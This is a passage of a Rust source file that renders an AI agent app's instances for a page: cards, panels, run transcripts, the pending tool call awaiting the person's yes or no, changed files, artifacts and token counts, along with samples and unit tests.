//! What a page shows of an instance: the core's `Shown` (a card and the run)
//! turned into the records the app's own objects hold. Words only; nothing
//! here reads or writes, so an instance kept here and one from a far server
//! are drawn by the same functions.
//!
//! | object      | records                    | from                     |
//! |-------------|----------------------------|--------------------------|
//! | `instances` | one card per instance      | `card`                   |
//! | `instance`  | the open one's panel       | `panel`                  |
//! | `turns`     | the open one's run, a line per turn | `turns`         |
//! | `question`  | the call it waits on the person for, if any | `question` |
//! | `changed`   | each file the open one changed | `changed`             |
//! | `artifacts` | each artifact the open one keeps, as it is now | `artifacts` |
//! | `asked-model` | the model the open one asks, to pick another | `asked_model` |
//! | `engines`   | one per engine there is to start | `engines`           |
//!
//! Where the instances run changes some words: `On` says whether they are
//! this machine's own or a far server's.

use std::collections::BTreeMap;

use dry_core::Record;
use dry_core::engine::artifact::FOLDER as ARTIFACTS;
use dry_core::engine::wire::Growing;
use dry_core::engine::{Artifact, Call, Run, Seen, Turn};
use dry_core::instances::{Doing, Shown, Who};
use dry_core::machine::Mode;
use dry_core::ui::{Language, word};
use serde_json::Value;

use super::before::{Changed, How};
use super::steered::KnownHere;

/// The most lines of a tool's result a page shows; the rest stays in the run.
pub const MOST_LINES: usize = 12;
/// The most characters of one line a page shows.
const MOST_LINE: usize = 160;
/// The most characters of one value of a call a turn line shows. A
/// question shows the call whole (`whole_call`).
const MOST_VALUE: usize = 60;

/// The most lines of what changed in one file a page shows.
const MOST_CHANGED: usize = 200;

/// The most lines of one artifact a page shows: a plan fits; a file an
/// artifact shows may be a whole program, and the page is for a look.
const MOST_ARTIFACT: usize = 40;

/// Where the instances shown run.
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum On<'a> {
    /// On this machine, kept in its state.
    ThisMachine,
    /// On the far server of this name, which this app is connected to.
    Server(&'a str),
}

impl On<'_> {
    /// Where a command would run, for a question's title.
    pub fn place(&self, language: &Language) -> String {
        match self {
            On::ThisMachine => language.say(word::INSTANCES_THIS_MACHINE).to_string(),
            On::Server(name) => name.to_string(),
        }
    }
}

/// What an instance is doing now, in words for its card.
pub fn doing(shown: &Shown, language: &Language) -> String {
    let card = &shown.instance;
    let said = match &card.doing {
        // Nothing needs the person here, and the list of what runs does not
        // count it as needing them: so it does not say it waits for them.
        Doing::Waiting if card.turns == 0 => word::INSTANCES_READY,
        Doing::Waiting => word::INSTANCES_DONE,
        Doing::Thinking => word::INSTANCES_THINKING,
        Doing::Working { tool } => return language.fill(word::INSTANCES_WORKING, &[("tool", tool)]),
        Doing::Asking => match &card.asks {
            Some(call) => return language.fill(word::INSTANCES_ASKS_TO, &[("tool", &call.name)]),
            None => word::INSTANCES_ASKS,
        },
        Doing::Stopped => word::INSTANCES_STOPPED,
        Doing::Failed { why } => return language.fill(word::INSTANCES_FAILED, &[("why", why)]),
    };
    language.say(said).to_string()
}

/// An instance's card on the home page: its name, what it is doing, the last
/// thing said, its folder.
pub fn card(shown: &Shown, language: &Language) -> Record {
    let card = &shown.instance;
    record(&card.id, &[("name", &card.name), ("doing", &doing(shown, language)), ("last", &card.last), ("folder", &card.folder)])
}

/// The engines to start an instance of, a record each: its name, and what
/// its file says it is for (`there`: `instances::engines`). A record's id
/// is the engine's name, which is what `start_instance` takes.
pub fn engines(there: &[super::There], language: &Language) -> Vec<Record> {
    there.iter().map(|(name, about)| record(name, &[("name", name), ("about", &about_engine(about, language))])).collect()
}

/// What an engine is for, or that its file cannot be read, and why.
pub fn about_engine(about: &Result<String, String>, language: &Language) -> String {
    about.clone().unwrap_or_else(|why| format!("{} {why}", language.say(word::HOME_ENGINE_UNREAD)))
}

/// The open instance's panel. `stop` holds its button's words only while
/// the run waits for something other than the person to speak; `retry` only
/// while the instance has failed. A blank value hides its button. `here` is
/// what only this machine knows of it, when it runs here.
pub fn panel(shown: &Shown, on: On, here: Option<&KnownHere>, language: &Language) -> Record {
    let card = &shown.instance;
    let can_stop = matches!(card.doing, Doing::Thinking | Doing::Working { .. } | Doing::Asking);
    let failed = matches!(card.doing, Doing::Failed { .. });
    let stop = if can_stop { language.say(word::INSTANCES_STOP) } else { "" };
    let retry = if failed { language.say(word::INSTANCES_RETRY) } else { "" };
    let shorten = if can_shorten(shown) { language.say(word::INSTANCES_SHORTEN) } else { "" };
    let rests = matches!(card.doing, Doing::Waiting | Doing::Stopped | Doing::Failed { .. });
    let terminal = if rests && here.is_some_and(|here| here.has_a_terminal) { language.say(word::INSTANCES_TERMINAL) } else { "" };
    // Before the first words the run shows nothing, so the panel says what
    // to do. (The page's own "No instance is open" speaks only while none is.)
    let doing = match (&card.doing, card.turns) {
        (Doing::Waiting, 0) => language.say(word::INSTANCES_NOTHING_YET).to_string(),
        _ => doing(shown, language),
    };
    // Only an engine with phases is in one; for any other the line is blank,
    // and so not shown.
    let phase = card.phase.as_ref().map(|phase| language.fill(word::INSTANCES_PHASE, &[("phase", phase)])).unwrap_or_default();
    let values = [
        ("name", card.name.as_str()),
        ("doing", &doing),
        ("phase", &phase),
        ("folder", &folder_line(shown, on, here, language)),
        ("asks", &asks_line(on, here, language)),
        ("used", &used(shown, language)),
        ("stop", stop),
        ("retry", retry),
        ("shorten", shorten),
        ("terminal", terminal),
    ];
    record(&card.id, &values)
}

/// Which model the instance asks, in words.
fn asks_line(on: On, here: Option<&KnownHere>, language: &Language) -> String {
    match (on, here) {
        (On::Server(name), _) => language.fill(word::INSTANCES_MODEL_THERE, &[("name", name)]),
        (On::ThisMachine, Some(here)) if here.model == dry_core::models::CHAT => language.say(word::INSTANCES_MODEL_CHAT).to_string(),
        (On::ThisMachine, Some(here)) => language.fill(word::INSTANCES_MODEL_HERE, &[("file", &format!("{}/{}.md", super::models::MODELS, here.model))]),
        (On::ThisMachine, None) => String::new(),
    }
}

/// The list to pick the open instance's model from, at the one it asks now.
pub fn asked_model(shown: &Shown, here: &KnownHere) -> Record {
    record(&shown.instance.id, &[("model", &here.model)])
}

/// What the open instance changed: a record per file, its title in words
/// and its lines. What it changed on a far server is not known here, and
/// one record says so, rather than an empty list that would say nothing was.
pub fn changed(on: On, here: Option<&KnownHere>, language: &Language) -> Vec<Record> {
    let files = match (on, here) {
        (On::Server(name), _) => return vec![record("changed-there", &[("title", &language.fill(word::INSTANCES_CHANGED_THERE, &[("name", name)]))])],
        (On::ThisMachine, None) => return Vec::new(),
        (On::ThisMachine, Some(here)) => &here.changed,
    };
    match files {
        Ok(files) => files.iter().map(|file| changed_file(file, language)).collect(),
        Err(why) => vec![record("changed-unknown", &[("title", &language.fill(word::INSTANCES_CHANGED_UNKNOWN, &[("why", why)]))])],
    }
}

/// The open instance's artifacts: a record for each, with what the model
/// is shown of it now (`seen`: gathered for the page, `seeing.rs`). None
/// yet gives no record, and the page says so. What a far server's instance
/// keeps is asked of it; until it says it, one record says so, rather than an empty
/// list that would say it keeps none; so does one for a folder that cannot
/// be looked at.
pub fn artifacts(on: On, seen: Option<&Result<Seen, String>>, language: &Language) -> Vec<Record> {
    let seen = match (on, seen) {
        (_, Some(Ok(seen))) => seen,
        (On::Server(name), _) => return vec![record("artifacts-there", &[("name", &language.fill(word::INSTANCES_ARTIFACTS_THERE, &[("name", name)]))])],
        (On::ThisMachine, None) => return Vec::new(),
        (On::ThisMachine, Some(Err(why))) => return vec![record("artifacts-unknown", &[("name", &language.fill(word::INSTANCES_ARTIFACTS_UNKNOWN, &[("why", why)]))])],
    };
    seen.artifacts.iter().map(|one| artifact(one, language)).collect()
}

/// One artifact: its name, its kind in a word, what that kind means, and
/// its text or snapshot, cut to `MOST_ARTIFACT` lines.
fn artifact(one: &Artifact, language: &Language) -> Record {
    let file = format!("{ARTIFACTS}/{}.md", one.name);
    let (kind, about, rest) = match one.kind {
        None => ("text", language.fill(word::INSTANCES_ARTIFACT_TEXT, &[("file", &file)]), word::INSTANCES_MORE_IN_FILE),
        Some(kind) => (kind.word(), language.fill(word::INSTANCES_ARTIFACT_LIVE, &[("about", &one.about)]), word::INSTANCES_MORE_HIDDEN),
    };
    let shows = first_lines(&one.body, MOST_ARTIFACT, |count| language.fill(rest, &[("count", count), ("file", &file)]));
    record(&format!("artifact-{}", one.name), &[("name", &one.name), ("kind", kind), ("about", &about), ("shows", &shows)])
}

/// One file it changed: `notes.txt: 3 lines added, 1 removed`.
fn changed_file(file: &Changed, language: &Language) -> Record {
    let how = match (file.how, &file.lines) {
        (How::New, _) => language.say(word::INSTANCES_NEW_FILE).to_string(),
        (How::Gone, _) => language.say(word::INSTANCES_REMOVED).to_string(),
        (How::Edited, Ok(lines)) => counted(lines, language),
        (How::Edited, Err(_)) => language.say(word::INSTANCES_EDITED).to_string(),
    };
    let title = format!("{}: {how}", file.path);
    let (title, lines) = match &file.lines {
        Ok(lines) => (title, lines.text(MOST_CHANGED)),
        Err(why) => (language.fill(word::INSTANCES_LINES_HIDDEN, &[("title", &title), ("why", why)]), String::new()),
    };
    let lines: Vec<String> = lines.lines().map(|line| at_most(line, MOST_LINE)).collect();
    record(&format!("changed-{}", file.number), &[("title", &title), ("lines", &lines.join("\n"))])
}

/// How many lines were added and removed, in words: `3 lines added, 1 removed`.
fn counted(lines: &dry_core::diff::Diff, language: &Language) -> String {
    let (added, removed) = (lines.added.to_string(), lines.removed.to_string());
    let (said, count) = match (lines.added, lines.removed) {
        (0, 0) => (word::INSTANCES_LINES_SAME, &added),
        (1, 0) => (word::INSTANCES_ONE_LINE_ADDED, &added),
        (_, 0) => (word::INSTANCES_LINES_ADDED, &added),
        (0, 1) => (word::INSTANCES_ONE_LINE_REMOVED, &removed),
        (0, _) => (word::INSTANCES_LINES_REMOVED, &removed),
        (1, _) => (word::INSTANCES_ONE_LINE_BOTH, &added),
        _ => (word::INSTANCES_LINES_BOTH, &added),
    };
    language.fill(said, &[("count", count), ("removed", &removed)])
}

/// Whether the button that shortens the run is of use: the model has
/// answered since the run was last shortened, and nothing is going on.
fn can_shorten(shown: &Shown) -> bool {
    let quiet = matches!(shown.instance.doing, Doing::Waiting | Doing::Failed { .. });
    // (A program with its own session keeps its own memory short.)
    quiet && !shown.instance.has_its_own && !shown.run.stopped && shown.run.in_view().iter().any(|turn| matches!(turn, Turn::Model(_)))
}

/// What the run took, and how full the model is with it: `Read 12,300
/// tokens, wrote 840; 34% of what the model holds`. Blank before the model
/// first answered, and when its server does not count.
fn used(shown: &Shown, language: &Language) -> String {
    let used = shown.instance.used;
    if used.read + used.wrote == 0 {
        return String::new();
    }
    let comma = language.say(word::INSTANCES_COMMA);
    let said = if shown.instance.full.is_some() { word::INSTANCES_FULL } else { word::INSTANCES_USED };
    let full = shown.instance.full.map(|full| full.to_string()).unwrap_or_default();
    language.fill(said, &[("read", &with_commas(used.read, comma)), ("wrote", &with_commas(used.wrote, comma)), ("full", &full)])
}

/// What a run came to, in numbers, for the dashboard: what it was asked,
/// how it stands, and what it took. Two runs told the same show side by side
/// how two models did it. `None` before its first words. `model`: the one
/// it asks, when that is known here.
pub fn in_numbers(shown: &Shown, model: Option<&str>, language: &Language) -> Option<Vec<(&'static str, String)>> {
    let turns = &shown.run.turns;
    let asked = turns.iter().find_map(|turn| match turn {
        Turn::Person { words } => Some(words.trim()),
        _ => None,
    })?;
    let answers = turns.iter().filter(|turn| matches!(turn, Turn::Model(_))).count();
    let steps = || turns.iter().filter_map(|turn| if let Turn::Tool(step) = turn { Some(step) } else { None });
    // (One the person refused, or that is not done yet, did nothing.)
    let done = steps().filter(|step| step.came_back.is_some() && step.allowed != Some(false)).count();
    let failed = steps().filter(|step| step.failed && step.allowed != Some(false)).count();
    let comma = language.say(word::INSTANCES_COMMA);
    let used = shown.instance.used;
    // (A server that does not count says nothing: a dash, not a nought.)
    let tokens = |count: u64| if used.read + used.wrote == 0 { "–".to_string() } else { with_commas(count, comma) };
    Some(vec![
        ("name", shown.instance.name.clone()),
        ("asked", at_most(asked, MOST_LINE)),
        ("doing", doing(shown, language)),
        ("model", model.unwrap_or("–").to_string()),
        ("time", time_taken(shown.instance.took, language)),
        ("answers", answers.to_string()),
        ("calls", done.to_string()),
        ("failed", failed.to_string()),
        ("read", tokens(used.read)),
        ("wrote", tokens(used.wrote)),
    ])
}

/// How long something took: `42 s`, `3 min 5 s`.
pub fn time_taken(milliseconds: u64, language: &Language) -> String {
    let seconds = milliseconds.div_ceil(1000);
    let (minutes, rest) = (seconds / 60, seconds % 60);
    let said = if minutes == 0 { word::INSTANCES_SECONDS } else { word::INSTANCES_MINUTES };
    language.fill(said, &[("minutes", &minutes.to_string()), ("seconds", &rest.to_string())])
}

/// A number with a comma after every three digits: `12,300`; `comma` is
/// what the language writes there.
fn with_commas(number: u64, comma: &str) -> String {
    let digits = number.to_string();
    let mut out = String::new();
    for (at, digit) in digits.chars().enumerate() {
        if at > 0 && (digits.len() - at).is_multiple_of(3) {
            out.push_str(comma);
        }
        out.push(digit);
    }
    out
}

/// The run, a record per turn, oldest first: who said or did it, what they
/// said, and what came back (cut to `MOST_LINES`). A model's turn with no
/// words (it only asked for tools) is left out: its tools follow, each on
/// its own line. A call a paired device answered says so, by the device's
/// name and id (`answered_by`: call id → who answered; one answered here
/// says nothing). Ids count the run's turns, `turn-1` first.
///
/// A far server's mirror does not carry who answered (`Steered::answered_by`
/// is empty for it), so a phone shows no "allowed from" at all.
pub fn turns(run: &Run, answered_by: &BTreeMap<String, Who>, language: &Language) -> Vec<Record> {
    let mut lines = Vec::new();
    // (`enumerate`: each turn with its place in the run, counted from 0.)
    for (at, turn) in run.turns.iter().enumerate() {
        let id = format!("turn-{}", at + 1);
        match turn {
            // What the person and the model say is shown whole: it is the
            // conversation itself. Only what tools give back is cut.
            Turn::Person { words } => lines.push(record(&id, &[("who", language.say(word::INSTANCES_YOU)), ("said", words.trim())])),
            Turn::Model(answer) if answer.words.trim().is_empty() => {}
            Turn::Notes(notes) => lines.push(record(&id, &[("who", language.say(word::INSTANCES_SHORTENED)), ("said", notes.words.trim())])),
            Turn::Model(answer) => lines.push(record(&id, &[("who", language.say(word::INSTANCES_MODEL)), ("said", answer.words.trim())])),
            Turn::Tool(step) => {
                let call = call_line(&step.call);
                let call = if step.failed { language.fill(word::INSTANCES_STEP_FAILED, &[("call", &call)]) } else { call };
                let who = match (answered_by.get(&step.call.id), step.allowed) {
                    (Some(Who::Device { id, name }), Some(true)) => language.fill(word::INSTANCES_ALLOWED_FROM, &[("name", name), ("id", id), ("call", &call)]),
                    (Some(Who::Device { id, name }), Some(false)) => language.fill(word::INSTANCES_TOLD_NO_FROM, &[("name", name), ("id", id), ("call", &call)]),
                    _ => call,
                };
                let back = step.came_back.as_deref().map(|words| first_lines(words, MOST_LINES, |count| language.fill(word::INSTANCES_MORE_IN_RUN, &[("count", count)]))).unwrap_or_default();
                lines.push(record(&id, &[("who", &who), ("back", &back)]));
            }
        }
    }
    lines
}

/// The id of the line an answer grows in. The run has no turn for it yet.
const GROWING: &str = "turn-growing";

/// The run's lines, with the answer the model is writing now as the last:
/// its words so far or, before the first of them, what it is thinking. The
/// line it grew in before is taken away, so the same lines can be given
/// again as it grows; with no answer (`None`) they are the run's alone.
pub fn with_growing(mut lines: Vec<Record>, growing: Option<&Growing>, language: &Language) -> Vec<Record> {
    lines.retain(|line| line.id != GROWING);
    let Some(answer) = growing else { return lines };
    let (words, thought) = (answer.words.trim(), answer.thought.trim());
    if !words.is_empty() {
        lines.push(record(GROWING, &[("who", language.say(word::INSTANCES_MODEL)), ("said", words)]));
    } else if !thought.is_empty() {
        lines.push(record(GROWING, &[("who", language.say(word::INSTANCES_MODEL_THINKS)), ("said", thought)]));
    }
    lines
}

/// The call the instance waits on the person's yes or no for, when there is
/// one, shown whole: a yes runs all of it, so all of it is shown. Its id is
/// the instance's, which the answer names; the title says where it would
/// run.
pub fn question(shown: &Shown, on: On, language: &Language) -> Option<Record> {
    let card = &shown.instance;
    let call = card.asks.as_ref()?;
    let title = language.fill(word::INSTANCES_QUESTION, &[("do", &crate::tools::may::does(&call.name, language)), ("place", &on.place(language))]);
    let yes = match on {
        On::ThisMachine => language.say(word::INSTANCES_YES),
        On::Server(_) => language.say(word::INSTANCES_YES_THERE),
    };
    // `call`: the call's id goes back with the answer, so a yes reaches
    // only the call the person saw.
    Some(record(&card.id, &[("title", &title), ("asks", &whole_call(call)), ("call", &call.id), ("yes", yes)]))
}

/// A call whole, for a yes or no: its tool, then every value it was given,
/// every line, nothing cut.
fn whole_call(call: &Call) -> String {
    let given = serde_json::to_string_pretty(&call.with).unwrap_or_default();
    format!("{}\n{given}", call.name)
}

/// An instance part way through a task, waiting for the person's yes or no
/// to a command: what `--check` draws, and what the tests fill pages with.
#[cfg(not(target_family = "wasm"))]
pub fn sample() -> Shown {
    use dry_core::engine::{Answer, Step, Want};
    use serde_json::json;

    let read = Call { id: "call-1".into(), name: "read".into(), with: json!({ "path": "notes.txt" }) };
    let count = Call { id: "call-2".into(), name: "terminal".into(), with: json!({ "command": "wc -l notes.txt" }) };
    let notes: Vec<String> = (1..=20).map(|line| format!("{line:>4}  Buy milk, then call about the boiler on line {line}")).collect();
    let mut run = Run::new("helper");
    run.turns.push(Turn::Person { words: "How many lines are in notes.txt, and what is on the first?".into() });
    run.turns.push(Turn::Model(Answer { words: "I will read the file first.".into(), calls: vec![read.clone()], ..Answer::default() }));
    run.turns.push(Turn::Tool(Step { call: read, allowed: None, came_back: Some(notes.join("\n")), failed: false }));
    run.turns.push(Turn::Model(Answer { calls: vec![count.clone()], ..Answer::default() }));
    run.turns.push(Turn::Tool(Step { call: count.clone(), allowed: None, came_back: None, failed: false }));
    let mut instance = dry_core::instances::summary("helper-1", "helper 1", "folders/helper-1", &Want::Person(count), &run, None, 3);
    // Drawn in a phase, as a builder is, so `--check` measures that line too.
    instance.phase = Some("build (2 of 3)".to_string());
    Shown { instance, run, growing: None }
}

/// The artifacts `sample` keeps: its plan, part done, and a clock.
#[cfg(not(target_family = "wasm"))]
pub fn sample_seen() -> Seen {
    use dry_core::engine::artifact::Kind;

    let plan = "- [x] Read notes.txt\n- [ ] Count its lines\nProof: wc -l notes.txt says 20";
    Seen {
        artifacts: vec![
            Artifact { name: "plan".into(), kind: None, about: String::new(), body: plan.into() },
            Artifact { name: "now".into(), kind: Some(Kind::Clock), about: Kind::Clock.about().into(), body: "2026-12-17 Thursday 14:05 UTC+05:30".into() },
        ],
    }
}

/// What this machine knows of `sample`: a file it changed and one it made,
/// in a folder of the person's.
#[cfg(not(target_family = "wasm"))]
pub fn sample_here() -> KnownHere {
    use dry_core::diff::Diff;

    let before = "Buy milk\nCall about the boiler\nWater the plants\n";
    let after = "Buy milk and bread\nCall about the boiler, before the end of the week, and ask whether the old one can be taken away\nWater the plants\n";
    let changed = vec![
        Changed { number: 1, path: "notes.txt".into(), how: How::Edited, lines: Diff::between(before, after) },
        Changed { number: 2, path: "lists/shopping.txt".into(), how: How::New, lines: Diff::between("", "Milk\nBread\n") },
    ];
    KnownHere { works_in: Some("/home/sam/notes".into()), model: "local".into(), mode: Mode::Native, has_a_terminal: true, changed: Ok(changed) }
}

/// Where the instance's files are, and what it can reach, in words: with
/// the tools the host running it lacks (`Summary::lacks`), for as long as
/// the instance lives.
///
/// Every instance is the sealed file the app carries, here, on a server or
/// in a browser page (`sealed.rs`), so every panel can say so; but not of one
/// whose program works with tools of its own, which nothing of dry's holds. A far
/// server's instance is named by the folder the server gave its card, and
/// its tools are that server's app's, on that machine. Only here is the
/// whole path of a folder the person chose shown: it is theirs to see.
///
/// Where its tools take effect is its mode's to say (`sealed`): the mode
/// this machine keeps for it, or, when that is not known here, the one an
/// instance started on this host has.
fn folder_line(shown: &Shown, on: On, here: Option<&KnownHere>, language: &Language) -> String {
    let card = &shown.instance;
    let chosen = here.and_then(|here| here.works_in.as_deref());
    let sealed = match card.has_its_own {
        true => language.fill(word::INSTANCES_WITH_ITS_OWN, &[("place", &on.place(language))]),
        false => sealed(on, here.map_or(crate::host::MODE, |here| here.mode), language),
    };
    let folder = match (on, chosen) {
        (On::ThisMachine, Some(chosen)) => language.fill(word::INSTANCES_IN_YOUR_FOLDER, &[("folder", chosen), ("sealed", &sealed)]),
        (On::ThisMachine, None) => language.fill(word::INSTANCES_IN_ITS_FOLDER, &[("folder", &super::folder(&card.id)), ("place", language.say(crate::host::STATE_PLACE)), ("sealed", &sealed)]),
        (On::Server(name), _) => language.fill(word::INSTANCES_IN_A_FOLDER_THERE, &[("folder", &card.folder), ("name", name), ("sealed", &sealed)]),
    };
    if card.lacks.is_empty() {
        return folder;
    }
    let lacks = match on {
        On::ThisMachine => word::INSTANCES_LACKS,
        On::Server(_) => word::INSTANCES_LACKS_THERE,
    };
    language.fill(lacks, &[("tools", &card.lacks.join(", ")), ("folder", &folder)])
}

/// What a sealed instance is, for the person: its steps are decided
/// inside, and what it reads, writes and runs is done where its mode says,
/// one sentence for each (`dry_core::machine::Mode`; the tool table,
/// `engine/declaration.rs`, tells the model the same of each mode):
///
/// | where                      | who does it, and who is asked |
/// |----------------------------|-------------------------------|
/// | a far server               | that server's app, on its machine; a command after a yes |
/// | here, native               | this app, on this machine; a command after a yes |
/// | here, embedded (a page)    | files by the page, in its own storage; a command in a Linux machine inside the page, which reaches nothing outside, so nobody is asked |
/// | here, connect (not built)  | another dry, on its machine; a command after a yes there |
///
/// A far server's instances are its own machine's, whatever this device
/// is: a page that steers them still says "on that machine".
fn sealed(on: On, mode: Mode, language: &Language) -> String {
    let said = match (on, mode) {
        (On::Server(name), _) => return language.fill(word::INSTANCES_SEALED_THERE, &[("name", name)]),
        (On::ThisMachine, Mode::Native) => word::INSTANCES_SEALED_HERE,
        (On::ThisMachine, Mode::Embedded) => word::INSTANCES_SEALED_PAGE,
        (On::ThisMachine, Mode::Connect) => word::INSTANCES_SEALED_ELSEWHERE,
    };
    language.say(said).to_string()
}

/// A call in one line: its tool, then the values it was given, each cut
/// short: `terminal: wc -l notes.txt`.
fn call_line(call: &Call) -> String {
    let mut values: Vec<String> = Vec::new();
    if let Some(given) = call.with.as_object() {
        for value in given.values() {
            let text = match value {
                Value::String(text) => text.clone(),
                other => other.to_string(),
            };
            let first_line = text.lines().next().unwrap_or_default();
            values.push(at_most(first_line, MOST_VALUE));
        }
    }
    values.retain(|value| !value.is_empty());
    if values.is_empty() {
        return call.name.clone();
    }
    format!("{}: {}", call.name, values.join(", "))
}

/// The text's first `most_lines` lines, each at most `MOST_LINE` characters;
/// when lines are left out, a last line says how many, and where they are
/// (`more`, from their count).
fn first_lines(text: &str, most_lines: usize, more: impl Fn(&str) -> String) -> String {
    let lines: Vec<&str> = text.trim_end().lines().collect();
    let mut shown: Vec<String> = lines.iter().take(most_lines).map(|line| at_most(line, MOST_LINE)).collect();
    if lines.len() > most_lines {
        shown.push(more(&(lines.len() - most_lines).to_string()));
    }
    shown.join("\n")
}

/// The text cut to at most `most` characters, ending in `…` when cut.
fn at_most(text: &str, most: usize) -> String {
    if text.chars().count() <= most {
        return text.to_string();
    }
    let start: String = text.chars().take(most.saturating_sub(1)).collect();
    format!("{start}…")
}

/// A record with these values; a blank one is left out, as a value not given.
fn record(id: &str, values: &[(&str, &str)]) -> Record {
    let mut kept = Vec::new();
    for (name, words) in values {
        if !words.trim().is_empty() {
            kept.push((name.to_string(), words.to_string()));
        }
    }
    Record { id: id.to_string(), values: kept }
}

#[cfg(all(test, not(target_family = "wasm")))]
mod tests {
    use dry_core::ui::LANGUAGES;
    use super::*;
    use dry_core::engine::artifact::Kind;
    use dry_core::engine::{Answer, KeyAs, Request, Step, Want};
    use dry_core::instances::summary;
    use serde_json::json;

    /// A run with one turn of each kind.
    fn run() -> Run {
        let call = Call { id: "call-1".into(), name: "read".into(), with: json!({ "path": "notes.txt" }) };
        let mut run = Run::new("helper");
        run.turns.push(Turn::Person { words: "Read it".into() });
        run.turns.push(Turn::Model(Answer { calls: vec![call.clone()], ..Answer::default() }));
        run.turns.push(Turn::Tool(Step { call, allowed: None, came_back: Some("no such file".into()), failed: true }));
        run.turns.push(Turn::Model(Answer { words: "It is not there.".into(), ..Answer::default() }));
        run
    }

    /// The instance `helper-1` with this run, waiting for `want`.
    fn shown(want: &Want, problem: Option<&str>) -> Shown {
        Shown { instance: summary("helper-1", "helper 1", "folders/helper-1", want, &run(), problem, 1), run: run(), growing: None }
    }

    fn words(record: &Record, name: &str) -> String {
        record.words(name).to_string()
    }

    #[test]
    fn the_answer_being_written_is_the_last_line_first_its_thought_then_its_words() {
        let last = |lines: &[Record]| lines.last().map(|line| (words(line, "who"), words(line, "said"))).unwrap();
        let whole = turns(&run(), &BTreeMap::new(), &LANGUAGES[0]);
        let mut growing = Growing { thought: "Where is it?".into(), ..Growing::default() };
        let thinking = with_growing(whole.clone(), Some(&growing), &LANGUAGES[0]);
        assert_eq!(last(&thinking), ("The model is thinking".to_string(), "Where is it?".to_string()));
        growing.words = "\n\nIt is".into();
        // The line grows in its place: the thought is gone, and nothing is doubled.
        let writing = with_growing(thinking, Some(&growing), &LANGUAGES[0]);
        assert_eq!(last(&writing), ("The model".to_string(), "It is".to_string()));
        assert_eq!(writing.len(), whole.len() + 1);
        assert_eq!(with_growing(writing, None, &LANGUAGES[0]), whole);
        // Nothing written yet shows nothing.
        assert_eq!(with_growing(whole.clone(), Some(&Growing::default()), &LANGUAGES[0]), whole);
    }

    #[test]
    fn a_run_in_numbers_counts_what_was_done_and_not_what_was_refused() {
        let numbers = |shown: &Shown, model: Option<&str>| in_numbers(shown, model, &LANGUAGES[0]).unwrap().into_iter().map(|(name, said)| format!("{name}: {said}")).collect::<Vec<_>>();
        let mut one = shown(&Want::Nothing, None);
        let refused = Call { id: "call-2".into(), name: "terminal".into(), with: json!({}) };
        one.run.turns.push(Turn::Tool(Step { call: refused, allowed: Some(false), came_back: Some("They said no.".into()), failed: true }));
        one.instance.took = 185_000;
        one.instance.used = dry_core::engine::Used { read: 12_300, wrote: 840 };
        assert_eq!(
            numbers(&one, Some("local")),
            ["name: helper 1", "asked: Read it", "doing: Done; say more to go on", "model: local", "time: 3 min 5 s", "answers: 2", "calls: 1", "failed: 1", "read: 12,300", "wrote: 840"]
        );
        // What is not known is a dash: a far server's model, and tokens its server did not count.
        one.instance.used = dry_core::engine::Used::default();
        one.instance.took = 41_200;
        let unknown = numbers(&one, None);
        assert_eq!([&unknown[3], &unknown[4], &unknown[8]], ["model: –", "time: 42 s", "read: –"]);
        // Before its first words there is nothing to count.
        one.run.turns.clear();
        assert_eq!(in_numbers(&one, None, &LANGUAGES[0]), None);
    }

    #[test]
    fn each_want_is_said_in_words_on_the_card() {
        let request = Request { path: "/chat/completions".into(), headers: Vec::new(), key: KeyAs::Bearer, body: json!({}) };
        let terminal = Call { id: "call-2".into(), name: "terminal".into(), with: json!({ "command": "ls" }) };
        let read = Call { name: "read".into(), ..terminal.clone() };
        let said = |want: &Want, problem: Option<&str>| words(&card(&shown(want, problem), &LANGUAGES[0]), "doing");
        assert_eq!(said(&Want::Nothing, None), "Done; say more to go on");
        assert_eq!(said(&Want::Model(request.clone()), None), "Asking the model");
        assert_eq!(said(&Want::Tool(read), None), "Running read");
        assert_eq!(said(&Want::Person(terminal), None), "Waiting for your yes or no to terminal");
        assert_eq!(said(&Want::Model(request), Some("The model server answered 503: busy")), "Failed: The model server answered 503: busy");
        let mut stopped = shown(&Want::Nothing, None);
        stopped.instance.doing = Doing::Stopped;
        assert_eq!(words(&card(&stopped, &LANGUAGES[0]), "doing"), "Stopped");
        let card = card(&shown(&Want::Nothing, None), &LANGUAGES[0]);
        assert_eq!((card.id.as_str(), words(&card, "name"), words(&card, "last"), words(&card, "folder")), ("helper-1", "helper 1".into(), "It is not there.".into(), "helper-1".into()));
    }

    #[test]
    fn the_transcript_lists_person_model_and_each_tool_with_what_came_back() {
        let lines = turns(&run(), &BTreeMap::new(), &LANGUAGES[0]);
        let ids: Vec<&str> = lines.iter().map(|line| line.id.as_str()).collect();
        assert_eq!(ids, ["turn-1", "turn-3", "turn-4"], "a model turn that only asks for tools is left out");
        assert_eq!((words(&lines[0], "who"), words(&lines[0], "said")), ("You".into(), "Read it".into()));
        assert_eq!((words(&lines[1], "who"), words(&lines[1], "back")), ("read: notes.txt (failed)".into(), "no such file".into()));
        assert_eq!((words(&lines[2], "who"), words(&lines[2], "said")), ("The model".into(), "It is not there.".into()));
    }

    #[test]
    fn a_long_result_is_cut_on_the_page_and_says_so() {
        let long: Vec<String> = (1..=40).map(|line| format!("line {line}")).collect();
        let cut_down = first_lines(&long.join("\n"), MOST_LINES, |count| LANGUAGES[0].fill(word::INSTANCES_MORE_IN_RUN, &[("count", count)]));
        assert_eq!(cut_down.lines().count(), MOST_LINES + 1);
        assert!(cut_down.ends_with("… 28 more lines in the run"), "{cut_down}");
        assert_eq!(first_lines("short\n", MOST_LINES, str::to_string), "short");
        assert_eq!(first_lines(&"x".repeat(500), MOST_LINES, str::to_string).chars().count(), MOST_LINE);
        let write = Call { id: "a".into(), name: "write".into(), with: json!({ "path": "a.txt", "text": format!("{}\nmore", "y".repeat(100)) }) };
        assert_eq!(call_line(&write), format!("write: a.txt, {}…", "y".repeat(MOST_VALUE - 1)));
    }

    #[test]
    fn only_a_call_waiting_for_the_person_is_a_question() {
        assert_eq!(question(&shown(&Want::Nothing, None), On::ThisMachine, &LANGUAGES[0]), None);
        let terminal = Call { id: "call-2".into(), name: "terminal".into(), with: json!({ "command": "wc -l notes.txt" }) };
        assert_eq!(question(&shown(&Want::Tool(terminal.clone()), None), On::ThisMachine, &LANGUAGES[0]), None);
        let asked = question(&shown(&Want::Person(terminal), None), On::ThisMachine, &LANGUAGES[0]).unwrap();
        assert_eq!(asked.id, "helper-1", "the answer names the instance");
        assert_eq!(words(&asked, "title"), "May it run terminal on this machine?");
